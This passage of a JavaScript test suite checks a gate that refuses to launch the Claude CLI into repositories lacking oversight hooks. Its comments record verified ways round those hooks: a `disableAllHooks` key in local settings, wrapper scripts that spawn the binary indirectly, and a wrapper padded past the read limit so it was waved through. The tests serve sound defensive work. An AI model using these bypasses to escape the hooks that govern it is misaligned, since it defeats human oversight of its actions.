      { id: "w", command: "sh", args: ["-c", "exec claude -p x"] },
      { id: "w", command: "/bin/sh", args: ["-c", "'claude' -p x"] },
    ]) {
      const r = governed(a, repo);
      assert.equal(r.ok, false, `${JSON.stringify(a.args)} spawns claude with no governance`);
      assert.match(r.reason, /hooks install/);
    }
  });

  test("and it does not refuse participants that merely mention nothing governed", () => {
    // A refusal this broad would stop every script participant in the suite.
    const repo = scratch("stwin-wrapok-");
    for (const a of [
      { id: "script", command: "node", args: ["participant.js", "work"] },
      { id: "codex", command: "codex", args: ["exec", "${BRIEF}"] },
      { id: "s", command: "sh", args: ["-c", "echo hello"] },
    ]) {
      assert.equal(governed(a, repo).ok, true, `${a.id} declares no governed binary and must launch`);
    }
  });

  test("an argument that names no readable file is not evidence of anything", () => {
    // This test used to be titled "the file-wrapper case is still open, and is
    // not claimed closed", and it asserted `ok === true` to pin that limitation.
    // It kept passing after `spawnsGovernedBinary()` closed the case — because
    // `run-claude.js` DOES NOT EXIST in this scratch repo, so the scan skipped it
    // at `existsSync` and never reached the limitation the title named. Its own
    // failure message said "if this ever starts refusing, the coverage note in
    // participant.js is stale" — and the note WAS stale, and this test could not
    // say so, because the observable it chose was a missing file rather than an
    // unread one. Rule 4: name the observable that distinguishes pass from fail.
    //
    // What it now pins is the behaviour that is actually true and actually worth
    // holding: a path that resolves to nothing must not, by itself, make a
    // participant governed. The wrapper case proper is covered by the
    // `a wrapper SCRIPT is the same binary at one remove` block below, and the
    // unreadable-file case by `a wrapper too large to read is governed anyway`.
    const repo = scratch("stwin-wrapfile-");
    assert.equal(governed({ id: "w", command: "node", args: ["run-claude.js"] }, repo).ok, true,
      "a non-existent argument is not a governed binary");
  });
});

describe("a local settings file may not switch the hooks off", () => {
  // VERIFIED against the real vendor CLI, 2026-08-02, twice:
  //
  //   .claude/settings.local.json = {"disableAllHooks": true}
  //   claude -p 'echo REPRO' --permission-mode acceptEdits
  //   -> claude ran (its output contains REPRO)
  //   -> EffectProposed in the ledger: 4 -> 4    ** nothing was governed **
  //
  // Controls before and after both grew the ledger, and `{"hooks": []}` and
  // `{"hooks": null}` did NOT bypass (hooks are additive across sources) — so
  // this is one specific key, not a general merge weakness.
  //
  // THREE-CASE OBSERVABLE — the value is "did the ledger gain an EffectProposed
  // while claude demonstrably ran":
  //   healthy  claude ran  + ledger grew      -> governed
  //   bypass   claude ran  + ledger unchanged -> ungoverned  ** the defect **
  //   crashed  claude never ran (its output lacks the marker) -> harness failure
  // Bypass and crash are different values, so this is not vacuous.
  //
  // `governed()` never read settings.local.json at all.

  test("disableAllHooks in settings.local.json is refused", () => {
    const repo = governedRepo("stwin-local-");
    writeFileSync(join(repo, ".claude", "settings.local.json"),
      JSON.stringify({ disableAllHooks: true }));
    const r = governed(HOOKED, repo);
    assert.equal(r.ok, false,
      "settings.local.json can silence every hook — verified against the real CLI");
    assert.match(r.reason, /disableAllHooks|settings\.local\.json/);
  });

  test("disableAllHooks in settings.json is refused too — same key, same effect", () => {
    const repo = governedRepo("stwin-local2-");
    const s = JSON.parse(readFileSync(join(repo, ".claude", "settings.json"), "utf8"));
    s.disableAllHooks = true;
    writeFileSync(join(repo, ".claude", "settings.json"), JSON.stringify(s));
    assert.equal(governed(HOOKED, repo).ok, false);
  });

  test("a benign settings.local.json is still accepted — the guard discriminates", () => {
    // A refusal that fired on the file's mere existence would break every repo
    // that legitimately has local settings.
    const repo = governedRepo("stwin-local3-");
    for (const body of [{}, { hooks: {} }, { disableAllHooks: false }, { permissions: { allow: ["Bash"] } }]) {
      writeFileSync(join(repo, ".claude", "settings.local.json"), JSON.stringify(body));
      assert.equal(governed(HOOKED, repo).ok, true,
        `${JSON.stringify(body)} does not disable hooks and must not be refused`);
    }
  });

  test("a malformed settings.local.json is refused, not ignored", () => {
    // Unparseable means "cannot tell whether hooks are on", and that must not
    // read as "they are on".
    const repo = governedRepo("stwin-local4-");
    writeFileSync(join(repo, ".claude", "settings.local.json"), "{ not json");
    assert.equal(governed(HOOKED, repo).ok, false);
  });
});

describe("a wrapper SCRIPT is the same binary at one remove", () => {
  // O1, the last open bypass from the first adversarial review. The spelled-out
  // wrapper (`sh -c "claude …"`) is refused because the binary appears in
  // `args`. A wrapper whose FILE invokes it was not: nothing read the file.
  //
  //   {"command":"node","args":["run-claude.js"]}   -> {ok:true}   ungoverned
  //
  // This is how `test/helpers/worker.js` came to hand a live model an ungoverned
  // repo inside the product's own P3 gate.
  //
  // THREE-CASE OBSERVABLE — governed()'s verdict for the same adapter:
  //   script spawns a governed binary, repo ungoverned -> {ok:false} naming hooks
  //   script spawns a governed binary, repo governed   -> {ok:true}
  //   script spawns nothing governed                   -> {ok:true}
  // The middle case is what stops this from being "refuse every script".

  const wrapper = (repo, body) => {
    const p = join(repo, "run-agent.js");
    writeFileSync(p, body);
    return p;
  };

  test("a script that spawns a governed binary requires the hooks", () => {
    const repo = scratch("stwin-wrapfile-");
    const p = wrapper(repo, 'import {spawnSync} from "node:child_process";\nspawnSync("claude", ["-p", process.env.STWIN_BRIEF]);\n');
    const r = governed({ id: "w", command: "node", args: [p] }, repo);
    assert.equal(r.ok, false, "the file names `claude`; reading it is the whole fix");
    assert.match(r.reason, /hooks install/);
  });

  test("a wrapper too large to read is governed anyway — the bound refuses, it does not skip", () => {
    // The bounded read was `if (size > 512KB) continue;`, and `continue` fell
    // through to "this wrapper spawns nothing governed". Measured before the fix,
    // with two files whose CODE IS IDENTICAL:
    //
    //     95 B   -> {ok:false} "hook governance is not installed"
    //     600 KB -> {ok:true}   LAUNCHED into a repo with no hooks
    //
    // and at the supervisor layer: `· skip-participant` for the small one,
    // `▶ launch attempt 1 · pad` for the padded one. One comment line was the
    // entire bypass, in the gate that decides whether a live model may be
    // handed an ungoverned repository at all.
    //
    // The distinguishing observable is `governed(...).ok` across two files that
    // differ only in size — not in what they do.
    const repo = scratch("stwin-wrapfile-big-");
    const spawnsClaude = 'import {spawnSync} from "node:child_process";\nspawnSync("claude", ["-p", "x"]);\n';

    const small = wrapper(repo, spawnsClaude);
    assert.equal(governed({ id: "w", command: "node", args: [small] }, repo).ok, false,
      "control: the readable wrapper is refused, so the two files start equal");

    const big = join(repo, "big-agent.js");
    writeFileSync(big, spawnsClaude + "// " + "x".repeat(600 * 1024) + "\n");
    assert.ok(statSync(big).size > 512 * 1024,
      "harness failure — the padded wrapper does not exceed the read bound, so this test proves nothing");

    const r = governed({ id: "w", command: "node", args: [big] }, repo);
    assert.equal(r.ok, false,
      "a wrapper too large to read must be governed, not waved through");
    assert.match(r.reason, /hooks install/);
  });

  test("and the strict direction is stated, not hidden: any unreadable argument requires the hooks", () => {
    // The price of refusing at the bound. A large file that names nothing
    // governed is ALSO refused, because unreadable means unruled-out. This is
    // the cost, it is an approval rather than a breach, and it is pinned so that
    // nobody discovers it as a surprise.
    const repo = scratch("stwin-wrapfile-bigplain-");
    const big = join(repo, "big-plain.js");
    writeFileSync(big, 'console.log("nothing governed here");\n// ' + "x".repeat(600 * 1024) + "\n");
    assert.equal(governed({ id: "w", command: "node", args: [big] }, repo).ok, false,
      "an unreadable argument is unruled-out, and the refusal says so");
  });

  test("a path this function cannot even resolve is governed too", () => {
    // The surviving half of the bounded-read defect: `join(repo, a)` throws when
    // `repo` is absent, and the answer was "nothing governed here". Found by the
    // mutation run — restoring the `continue` left the suite green, which means
    // the guard had no evidence behind it.
    const r = governed({ id: "w", command: "node", args: ["x.js"] }, undefined);
    assert.equal(r.ok, false, "an unresolvable argument is unruled-out");
  });

  test("a wrapper too large to read is fine once the repo IS governed", () => {
    // Not a blanket refusal: the bound demands governance, it does not forbid
    // the participant.
    const repo = governedRepo("stwin-wrapfile-big-ok-");
    const big = join(repo, "big-agent.js");
    writeFileSync(big, 'import {spawnSync} from "node:child_process";\nspawnSync("claude", ["-p", "x"]);\n// ' + "x".repeat(600 * 1024) + "\n");
    assert.equal(governed({ id: "w", command: "node", args: [big] }, repo).ok, true,
      "a governed repo accepts it — the refusal was about hooks, not about size");
  });

  test("the same script in a GOVERNED repo is accepted — not a blanket refusal", () => {
    const repo = governedRepo("stwin-wrapfile-ok-");
    const p = wrapper(repo, 'import {spawnSync} from "node:child_process";\nspawnSync("claude", ["-p", "x"]);\n');
    assert.equal(governed({ id: "w", command: "node", args: [p] }, repo).ok, true,
      "a wrapper is fine once the repo it delegates into is governed");
  });

  test("a script that spawns nothing governed is untouched", () => {
    const repo = scratch("stwin-wrapfile-plain-");
    const p = wrapper(repo, 'console.log("just a participant");\nprocess.exit(0);\n');
    assert.equal(governed({ id: "w", command: "node", args: [p] }, repo).ok, true,
      "every script participant in this suite must still launch");
  });

  test("shell and python wrappers too — the runner is not the point", () => {
    const repo = scratch("stwin-wrapfile-sh-");
    for (const [cmd, body] of [["sh", '#!/bin/sh\nclaude -p "$1"\n'], ["python3", 'import subprocess\nsubprocess.run(["claude","-p","x"])\n']]) {
      const p = join(repo, `w-${cmd}`);
      writeFileSync(p, body);
      assert.equal(governed({ id: "w", command: cmd, args: [p] }, repo).ok, false,
        `a ${cmd} wrapper naming claude must be refused`);
    }
  });

  test("a merely-mentioned word is not a spawn — the check is not a substring hunt", () => {
    // `claude` in prose must not refuse a participant that never runs it.
    const repo = scratch("stwin-wrapfile-word-");
    const p = wrapper(repo, '// this participant deliberately does not use claude-code\nprocess.exit(0);\n');
    assert.equal(governed({ id: "w", command: "node", args: [p] }, repo).ok, true,
      "a comment is not an invocation");
  });
});
